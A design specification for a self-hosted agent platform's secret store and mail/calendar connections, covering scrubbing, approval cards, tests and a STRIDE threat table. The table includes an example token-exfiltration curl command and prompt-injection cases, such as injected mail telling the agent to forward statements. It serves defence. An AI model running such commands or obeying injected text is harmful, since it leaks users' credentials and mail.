| Prompt to the model (C0) | Checked before each provider call; a match is replaced and logged as a count. |
| The scrub set (I-9) | **Per turn, not install-wide:** the speaker's own held values and connection tokens, circle secrets (provider keys, OAuth client secrets, the sandbox token) and the run's minted set; decrypted for the step and dropped after it. No install-wide plaintext cache. From a file credential only real secret fields (`private_key`, `client_secret`, a PEM body) and high-entropy lines, so boilerplate never becomes a "secret". A listing failure takes the fail-closed `Unchecked` path. Keyed-hash matching is used where the encoding allows (the exact value). |
| `web_fetch` | Refuses an address carrying anything in the turn's scrub set or shaped like a key (today's rule, wider set). |
| Connection clients | `GuardedConnector`, no redirects, recorded hosts only (§3g); untraced; logging category at Warning; exceptions rethrown scrubbed; provider bodies never echoed. |
| OpenTelemetry | As `Telemetry.cs` today; plus no `[Audit]` member on any connection message and no span tag carrying an address or label. |
| Wolverine and Marten | Ids-only messages; no secret in an event. A test walks every message and event type. |
| Secret routes | §3: header + `Origin` check, JSON bodies, raw reads, no HTTP logging, no echo in ProblemDetails. |
| Proxy hop (M-5) | On an install whose reverse proxy is on another host (APPSVR2's Traefik), the hop to the core is plain HTTP on the LAN; the admin docs say so, and the deployment `doctor` warns in bring-your-own-proxy mode. |
| Browser | Masked fields; never in drafts; cleared after send; the owner sees a fingerprint (§1), never characters of a value. |
| Write-only store | No endpoint, admin page, bundle or command returns a stored secret. Tokens Meshstead verifies should be stored as hashes; **today none are** (M-3): fix when deployment step 8 (rotation) is planned (the sandbox keeps a hash, the core the token; the setup token stored hashed). |

## 9. The UI

**My connections** (each person): one row per connection with provider, label, account, what it allows in
words, status and its fix, last used (when, which agent, a chat link if the viewer may see it), delegations
and room shares, and Reconnect, Change access, Share, Remove. *Kept for chats* (C6): held values with chat and
expiry. *Recent use:* 90 days. *Add:* the easy default first, the trade-off in one line.

**Admin → Connections:** per person, counts by kind and status, last use; no addresses, labels, fingerprints
or values. An admin may remove a person's connection ("by <admin> for <owner>", owner notified) and nothing
else. **Admin → Connections setup:** the Google wizard, provider plug-ins, LAN allowlist, the app-password
switch, self-test results. **Admin → System:** key id, recovery key confirmed, backups needing older keys.

**Members are told when an admin changes what their data passes through (I-16):** a model provider's base
address, the circle's OAuth client (which breaks every Google connection), or a provider plug-in.

**Prompts per common task (I-18).** Target: no task a person repeats daily costs more than one tap.

| Task | Prompts | Target |
|---|---|---|
| Connect Fastmail (token on My connections) | paste, step-up | once |
| A member's first Google connect (after admin setup) | Connect, Continue, step-up, account chooser, unverified warning (2 taps), consent | once per person, ≤ 7 taps |
| Agent reads my mail in a private chat | none | 0 |
| Same in a shared room | "Use your Google account here?" | 1 per chat |
| Label or archive | card, then "always allow" | 0 after the first |
| Send a reply | one card | 1 per send (Question 7 is about jobs) |
| Agent needs an API key (C6) | one card | 1 per chat with chat lifetime; the last choice is remembered |
| Reconnect after expiry | Reconnect card, consent | rare |

## 10. Threats (STRIDE)

| # | Threat | Example | Controls |
|---|---|---|---|
| S1 | Spoofing the owner | Amanda's turn uses Jeff's Gmail; a skill says "use Jeff's account" | §7 resolver, root initiator on every branch |
| S2 | Spoofing the account | A stolen cookie swaps a member's token for the attacker's mailbox | Action-bound step-up (§5); same-`sub` reconnect; audit and notice |
| S3 | Account takeover by link; OAuth CSRF | Alice gets Bob to finish her Connect | Bound page checks the intended person; state only after Continue; flow cookie; PKCE; `iss` (§3c, §4) |
| S4 | Phishing card | Injected text asks for a bank password | Server-rendered half, catalog hosts, no field for sign-in domains, refusal in not-clean turns, rate limits (§3b, §3d) |
| T1 | Tampering at rest | A database writer moves a blob or edits `Hosts` | Length-prefixed associated data; binding inside the payload (§1) |
| T2 | Tampering with the action | Injected mail sets Bcc or a long tail | Full send card, Send disabled until expanded, new-address marking (§6) |
| T3 | Cross-site submission | A same-site preview page posts a value to an open card | Header + `Origin` check, JSON only, previews on another domain (§3) |
| R1 | Repudiation | "Who sent this?" | `ConnectionAudit`, `ConnectionUse`, "by admin for owner" |
| I1 | Disclosure to the model | A script echoes `$TOKEN` | Placeholders; real values only to approved scripts; output scrubbed (§7, §8) |
| I2 | Telemetry and logs | A token or address in a span or log | §8; capture tests at Trace |
| I3 | Backup | A stolen backup set | No KEK, no DP ring; recovery key elsewhere (§1) |
| I4 | Room members | Mail summarised into the family room | `Person(owner)` scope, narrowed outputs; room share calendar-only (§6, §7) |
| I5 | Exfiltration from a run | `curl -d "$TOKEN" https://api.github.com/gists` | Placeholders by default; per-run egress; read-only workspace; real values only to approved scripts (§7) |
| I6 | Transcript | A key pasted into chat | Pre-send check incl. Fastmail and app-password shapes (§3f) |
| I7 | Durable messages | A value in a Wolverine envelope | Ids only; endpoints write the blob (§2) |
| I8 | Cross-person oracle | A member tests a guess against another's password | Paste check and scrub set use only the speaker's own values (§3f, §8) |
| I9 | Core as an SSRF proxy | A connection pointed at `postgres:5432` | `GuardedConnector`, recorded hosts, admin LAN allowlist (§3g) |
| D1 | Lost KEK | Disk dies, no recovery key | Reconnect only (§1) |
| D2 | Expired or revoked grant | Testing-mode 7 days, password change | Daily check, Reconnect card (§4) |
| E1 | Injected send | "Forward the statements to x" | Send always asks, never widened; new-address marking (§5, §6) |
| E2 | Delegation creep | A room share used to read reset links | Room share calendar-only; mail delegation deferred; pause on membership change; no guests (§7) |
| E3 | Admin overreach | An admin reads a token | No read path; see residual |
| E4 | Sandbox to store | A run reads another person's secrets | Sandbox holds no keys or ciphertext; only the speaker's minted set |

**Residual, stated in the docs.** Root on a self-hosted box can read the KEK and memory. An app password
grants the whole mailbox at the provider. In real-value mode a run that holds a value can transform it past
the scrubber; the approval and the approved-script rule are the control. **An admin is trusted with more than
"no read path" suggests (I-16):** the model provider's base address receives everything an agent reads from
anyone's mail (Question 8); an admin installs provider plug-ins whose token endpoints see codes and
verifiers; an admin can replace the OAuth client (breaking every Google connection) or reissue an invite and
take over a member's sign-in. Each is audited and notified (§9), not prevented.

## 11. Bring your own model key, and password managers

- **A person's own model key** (later): the storage hook only. `SecretBlob.Owner` can be a person and the
  provider record gains an optional owner. Resolution is deferred (prompt head, usage, fallback chains, who
  pays in shared rooms).
- **Import from a password manager** (later): hook now (`Source`: `stored` or `external(sourceConnectionId,
  itemRef)`, an `ISecretSource` interface, values on the minted-per-run path). Build only for scoped
  machine-access products (Bitwarden Secrets Manager, 1Password service accounts, OpenBao/Vault). A personal
  Bitwarden or Vaultwarden vault needs the master password or unlocked vault key to read one item, which is
  every secret the person has, on a server: rejected in favour of the card.

## 12. Milestones

| Step | Contents | Done when |
|---|---|---|
| S1 Spike | §3g's verify list. **Starts now**, beside C0. | Each item confirmed or the wizard changed |
| C0 Scrubbing | Tool-result and prompt scrubbing, the per-turn scrub set, multi-pattern matcher | The leak tests for results pass; no regression in argument scrubbing |
| C1a Store | `SecretBox`, `IKeyWrap` (file), provider-key migration keeping the DP payload one release | A model key round-trips; a rollback reads the old payload |
| C1b Keys for today's install | `keys.sh init/show/rotate`, the bind mount and uid, `backup.sh` without the DP ring and with the `KekId` index, a scripted restore, the exposure bulk action. Replaced later by deployment steps 3–8 (`install`, `doctor`, `backup`/`restore`, `secrets rotate`). | A restore on a fresh host with the recovery key reads a model key; without it, "enter it again"; no backup file holds the KEK |
| C2a Step-up | §5's design, `StepUpChallenge`, lost-passkey path | An assertion for one action can't confirm another |
| C2b Connections and mail read | `Connection`, My connections, Admin view, Fastmail token and IMAP app password entered on the page, `GuardedConnector` clients, mail read tools, paste check | A person reads their Fastmail inbox through the agent; the leak suite passes |
| C2c Connect card | `request_connection` (`connect:` only), the bound page, setup links | Connect from chat works on desktop and phone; a link opened by another person is refused |
| C3 Google | Wizard, self-test, flow, refresh, `CheckConnection`, Gmail and Calendar read | S1's findings in; self-test passes on APPSVR2 |
| C4 Acting | organize, send, calendar write, delete; clean derivation; send card | Main design M3 success line |
| C5 Sharing | Calendar delegation and room share, use log | A family calendar brief posts to a shared room |
| C6 Credentialed runs | Per-run egress (designed first, as its own component), one-shot container, placeholder mode, text and file cards, lifetimes, `RunGrant` | A bearer-token script runs unchanged and its run never holds the token |
| C7 Real values | Real-value mode for admin-approved extension scripts | An existing mail script runs unchanged with its token as an environment variable |
| Later | Password-manager sources, a person's model key, TPM KEK, hosted client, mail delegation with per-use approval | — |

Fix when the milestone is planned (recorded, not dropped): hashed sandbox and setup tokens (deployment step
8); dev workspaces §7 previews on a separate domain (dev workspaces); the memory adapter's owner-scope retain
(M1d); person removal's cascade (its own design).

### Tests (each with the mutation that turns it red)

Store and keys:
- `two_encryptions_of_one_value_use_different_unwrapped_deks_and_nonces` — reuse one DEK per owner (the test
  unwraps and compares DEKs, not stored bytes).
- `a_blob_fails_to_decrypt_when_any_bound_field_differs` — one case per field, each its own mutation: drop
  org; drop owner; drop secret id; drop purpose; drop the version.
- `associated_data_fields_cannot_shift_across_a_separator` — join fields with `|` instead of length prefixes.
- `hosts_edited_in_the_document_are_ignored_and_audited` — resolve hosts from the document copy.
- `the_backup_set_holds_neither_kek_nor_dp_ring` — two mutations: back up the configuration directory
  including `/etc/meshstead/keys`; put `/data/keys` back in the tarball.
- `restore_without_the_recovery_key_marks_secrets_unreadable_and_restores_the_rest` — fail when a `KekId` is
  missing.
- `rotate_rewraps_every_dek_and_keeps_the_old_kek_until_confirmed` — delete the old KEK before the last batch.
- `the_exposure_action_revokes_every_grant_and_marks_every_connection` — rotate only.

Values never escape:
- `after_entry_the_value_is_in_no_table_event_message_log_or_span` — seed a unique value, run the entry flow
  end to end with logs captured **at Trace** and spans in memory, then scan every table in the Marten,
  Identity and Wolverine schemas (envelopes and dead letters included), every event, log line and span
  attribute for the value and its encodings. Mutations, separately: the value in the stream event; in the
  resume message; the request body logged at Debug; a span tag.
- `a_cross_site_post_to_a_secret_route_is_refused` — two mutations: drop the `Origin` check; accept multipart.
- `the_agent_is_told_provided_and_never_the_value` — include the value in the result text.
- `only_the_speaker_sees_or_answers_the_card_in_a_shared_room` — set the audience to the room.
- `a_reply_lifetime_value_is_gone_after_every_kind_of_turn_end` — cases completed, failed, timed out, sent away;
  mutation: delete only on `TurnCompleted` (sweep off).
- `a_chat_lifetime_value_is_erased_with_the_chat` — leave held values out of `ThreadEraser`.
- `a_pasted_fastmail_token_or_app_password_is_not_stored` — use today's `KeyShapes` only.
- `the_paste_check_matches_only_the_posters_own_values` — match against all members' values.
- `a_service_account_json_adds_only_its_private_key_to_the_scrub_set` — add every 16+-character line.
- `the_scrub_set_holds_only_the_speakers_and_circle_secrets` — list every connection in the org.

Cards, links and step-up:
- `the_card_hosts_come_from_the_catalog_not_the_model` — take hosts from the call's arguments.
- `a_known_name_asked_for_new_hosts_shows_a_card` — attach by name alone.
- `a_text_card_naming_an_oauth_provider_offers_connect_and_no_field` — drop the provider check.
- `a_non_catalog_card_in_a_not_clean_turn_is_refused` — check cleanliness of this turn's steps only.
- `a_value_sent_after_its_turn_ended_is_refused` — check only that the card was unanswered.
- `a_connect_link_opened_by_another_person_is_refused_and_audited` — check only the nonce.
- `no_oauth_state_exists_until_continue` — create the state with the link.
- `oauth_callback_in_the_same_persons_second_browser_is_refused` — drop the flow-cookie check (same person, so
  the person check alone passes).
- `a_setup_link_value_becomes_the_holders_connection` — assign it to the asker.
- `a_step_up_for_one_action_cannot_confirm_another` — omit the action hash from the challenge.
- `adding_or_widening_without_step_up_is_refused` — remove the check from widen.

Resolution, sharing and approvals:
- `a_skill_learned_in_jeffs_inbox_used_in_amandas_turn_reaches_only_her_connection_or_none` (skills §6) —
  resolve by label across the org.
- `a_delegated_use_in_an_agent_initiated_chain_resolves_nothing` — drop the root check on the delegation branch.
- `a_room_share_pauses_when_the_room_gains_a_member` — skip the membership comparison.
- `a_guest_never_receives_a_room_share` — treat guests as members.
- `a_room_share_cannot_carry_mail_read` — allow any read capability on a room share.
- `a_personal_connection_in_a_shared_room_asks_its_owner_first` — skip the shared-room check.
- `a_mail_read_in_an_earlier_turn_leaves_this_turn_not_clean` — derive clean from this turn's steps only.
- `another_persons_message_leaves_the_turn_not_clean` — taint on tool results only.
- `send_is_never_offered_allow_for_this_reply` — offer a `TurnKey` on send.
- `send_is_never_offered_always_allow` — offer a `StandingKey` on send.
- `send_is_never_delegable` — accept `mail.send` in a delegation.
- `an_encoded_new_recipient_is_marked_on_the_card` — mark only addresses found verbatim in outside content.
- `send_stays_disabled_until_a_long_body_is_expanded` — enable Send on render.
- `connection_reads_never_provide_addresses` — set `ProvidesAddresses` on mail read.
- `an_admin_sees_counts_and_status_but_no_address_or_fingerprint` — serialise the full `Connection`.

Tokens and hosts:
- `two_turns_refreshing_at_once_make_one_refresh_call` — drop the advisory lock.
- `a_rotated_refresh_token_is_saved_before_the_access_token_is_used` — commit after use.
- `invalid_grant_sets_needs_reconnect_and_is_not_retried` — classify it as transient.
- `granted_scopes_not_requested_scopes_are_recorded` — store the requested list.
- `an_unverified_email_in_the_id_token_is_refused` — skip `email_verified`.
- `a_removed_connection_is_revoked_at_the_provider_even_when_the_first_attempt_fails` — delete the blob before
  the revoke.
- `removing_one_of_two_connections_to_one_google_account_does_not_revoke_the_grant` — revoke on every removal.
- `revoke_sends_the_token_in_the_body_not_the_query` — build `?token=`.
- `a_connection_host_resolving_to_a_private_address_is_refused` — use a plain `HttpClient`.
- `jmap_session_urls_outside_the_recorded_hosts_are_refused` — trust the session object.
- `a_provider_error_never_echoes_its_body_or_the_token` — rethrow the inner exception.
- `no_span_or_log_line_carries_an_account_address` — tag the span with `Account`.

Credentialed runs (C6, C7):
- `a_placeholder_is_swapped_only_in_headers_to_its_hosts` — swap in bodies, or for any host.
- `an_unknown_placeholder_is_blocked` — pass it through.
- `a_run_reaches_only_its_secrets_hosts_on_443` — reuse the workspace's package allowlist.
- `every_credentialed_run_mounts_the_workspace_read_only` — mount read-write in private rooms.
- `a_real_value_reaches_only_an_approved_script_by_hash` — approve by script path.
- `the_secret_is_in_env_not_argv_and_the_container_is_gone_after` — pass via argv; keep the container.
- `an_earlier_process_cannot_read_the_runs_environ` — run in the long-lived workspace container.
- `removing_a_connection_mid_run_removes_the_container` — revoke only the stored blob.
- `run_output_echoing_the_token_is_scrubbed` — scrub with the speaker's set but not the run's minted set.

### Live checks on APPSVR2 (throwaway accounts)

S1, then: the wizard against today's console; an unticked scope shows its gap; a revoke at
myaccount.google.com shows Reconnect within a day; a Gmail app password over IMAP; a read-only Fastmail token
if available; Connect on a phone (PWA) at home on Wi-Fi and the paste-back mode; and with OTLP pointed at a
local collector, the exported spans and container logs grepped for a seeded value and the account address.

## 13. Changes to earlier specs

- **Deployment §5:** the backup set drops the Data Protection ring, adds a `KekId` index and excludes the key
  directory from "the configuration"; restore asks for recovery keys. The round-trip test reads a model key
  with the recovery key.
- **Deployment §6:** the KEK is a new install secret outside the environment file; "the key ring is in every
  backup set" is replaced by §1; the wrapping option becomes `IKeyWrap`; hashed tokens (§8) join step 8.
- **Dev workspaces §6:** "credentials inside a workspace" stays an anti-goal; credentialed runs use one-shot
  containers and the new per-run egress (§7), not the workspace's gate. Its write-egress credentials are
  "encrypted with the Data Protection key ring": now `SecretBox` (M-14).
- **Dev workspaces §7:** previews on a registrable domain other than `PublicUrl`'s (§3).
- **Main design §8:** "per call" for MCP servers means per turn at most (§7).

## 14. Prior art

From two web research reports of 2026-11-15 (`.superpowers/research/secrets-harnesses-A.md`,
`secrets-platforms-B.md`); vendor and third-party claims are evidence, and unconfirmed ones are in S1.

| Idea (where seen) | Verdict | Where it landed |
|---|---|---|
| Agent-requested secret card, value straight to the store (OpenHands, OpenClaw) | **Adopt**, staged | §3b for connections now; §3d for text and files with C6, with catalog hosts and a server-rendered half because model text can phish. |
| Bound connect page on our own origin (MCP URL-mode elicitation; the COAT fix) | **Adopt** | §3c; setup links only to signed-in members. |
| Tools declare secrets; the host injects them, never as parameters (Arcade, Hermes, Claude plug-ins) | **Adopt** | Built-in tools by capability; extensions by `requires_secrets`; run tools take names only. |
| Credential-free sandbox, placeholder swap at egress (Claude cloud, OpenClaw, Infisical, TRM Labs) | **Adopt as the default for runs** | §7, C6, before real values (C7). |
| Write-only store, hashed keys, envelope encryption, rotation (Composio's May 2026 remediation; Nango can't rotate) | **Adopt**; soft delete **rejected** | §1, §8; removal revokes upstream, so a recoverable copy is only something to steal. |
| Shared rooms: ask the owner before a personal credential, attribute it (Claude Tag) | **Adapt** | §7; one owner per credential, so an agent's account is a person-owned connection. |
| Explicit, expiring delegation; run-scoped short-lived tokens (Vault leases, Pipedream) | **Adopt**, narrowed | §7 (calendar only in v1), `RunGrant`, access tokens only. |
| Published, never-verified Google client for a household (Home Assistant) | **Adopt** | §3g. |
| Secrets in chat scrubbed afterwards; disconnect without upstream revoke | **Reject** | §3f, §2. |

## 15. Rulings

Each: the ruling, why, and the cost if wrong.

1. **Clean is defined, taint is the rest, derived like `ReadPrivate`; send has no "allow for this reply"**
   (C-1). Why: per-turn taint was laundered by the next message. Cost if wrong: more cards on long agentic
   sessions; recoverable by adding narrow pure-tool declarations.
2. **v1 room share is `calendar.read` only; mail delegation deferred; a share pauses when the room grows;
   guests excluded; the root-initiator check is on every resolver branch** (C-2). Why: a mailbox holds reset
   links, so shared mail read is account takeover. Cost if wrong: households wait for shared mail triage.
3. **Credentialed runs are off until per-run egress is designed and built as its own component; placeholders
   ship before real values; every credentialed run mounts the workspace read-only** (C-3). Why: dev §6 is not
   a data barrier and a host is not a tenant. Cost if wrong: mail scripts run unchanged only at C7.
4. **Step-up is its own milestone (C2a), action-bound, no time window** (I-2). Why: it guards seven actions and
   didn't exist. Cost if wrong: one extra passkey tap per rare action.
5. **C1 is split into C0, C1a and C1b, and C1b works on today's compose install with `keys.sh`** (I-11). Why:
   the CLI, installer and restore don't exist. Cost if wrong: a little script later replaced by the CLI.
6. **C2 is split into step-up, connection plus mail read, and a `connect:`-only card; text and file cards move
   to C6** (I-13). Why: nothing can use a held value before C6. Cost if wrong: an API key for a script waits
   for C6.
7. **Every connection client uses `GuardedConnector` and recorded hosts; LAN servers need an admin allowlist**
   (I-5). Why: the core sits on the database and sandbox networks. Cost if wrong: one admin step for a LAN
   mail server.
8. **The scrub set is per turn (speaker, circle, run), not install-wide** (I-9). Why: no plaintext cache, no
   guessing oracle, no censorship by boilerplate. Cost if wrong: a value leaked into another person's turn
   isn't scrubbed there; that turn could only have it through a bug the resolver tests pin.
9. **The Data Protection ring leaves the backup set; the KEK is backed up only as the recovery key the
   operator types back at creation.** Why: a backup must not forge cookies or decrypt secrets. Cost if wrong:
   a restore signs everyone out; a lost recovery key means reconnecting.
10. **Mail and calendar ship as built-in core tools first.** Why: the token never leaves the core, and the
    egress scripts need doesn't exist. Cost if wrong: scripts arrive at C7.
11. **App passwords are offered beside Google OAuth, behind an admin switch that defaults on.** Why: the
    quickest path that works; the card states the trade-off. Cost if wrong: an admin turns it off.
12. **S1 starts now.** Why: it needs over a week of wall-clock time and decides the wizard. Cost if wrong: a
    throwaway Google project.

## Questions for Jeff

1. **Default lifetime of a held value (C6).** Recommendation (the reviewer's, which I adopt): *For this chat*
   in a private chat, *For this reply* in a shared room, and remember each person's last choice per service.
   The value is encrypted, usable only in the speaker's turns and only through placeholders to its hosts;
   re-asking every message is what drives people to paste keys into chat. Cost if wrong: a held value lives
   up to 30 days in a private chat it was meant for once.
2. **Mail delegation to another person at all in v1.** Recommendation: no; it arrives with per-use owner
   approval. A filtered view (one label) is the alternative. Cost if wrong: a spouse can't triage the other's
   inbox for a release.
3. **LAN-only installs (`.lan`, `.local`, bare IP) and Google.** Recommendation: offer the paste-back flow
   (Desktop client), with the wizard saying a real domain is smoother. The alternative is to require a real
   domain. Cost if wrong: a clunky copy-the-address step on those installs, or those installs get no Google.
4. **How often step-up interrupts.** Recommendation: one passkey assertion per listed action, bound to it,
   no window. The alternative is a 5-minute window covering all of them. Cost if wrong: an extra Face ID tap
   when changing several connections at once.
5. **The "Send as text" override on the paste check.** Recommendation: keep it for shape-only matches (hashes
   and ids look like keys), never for an exact match of the poster's own held value. The alternative is no
   override. Cost if wrong: a real key sent past the warning, or false positives that can't be sent.
6. **Improvised credentialed commands before placeholders.** Recommendation: none; improvised commands only
   ever get placeholders, and real values go only to admin-approved scripts (C7). Cost if wrong: an agent
   can't use a real value in a one-off command, even for its owner.
7. **Sending without a card.** Recommendation: never in v1, jobs included; a job drafts and tells the owner.
   The alternative is a standing rule for sends to the owner's own addresses only. Cost if wrong: a morning
   job can't mail its owner a brief.
8. **The admin's model endpoint sees what agents read from members' mail.** Recommendation: accept and state
   it (members are notified when it changes), since the model must read what it summarises. The alternative is
   per-person model choice for connection reads, which is the deferred own-key feature. Cost if wrong: a
   member's mail goes to a provider the admin chose.
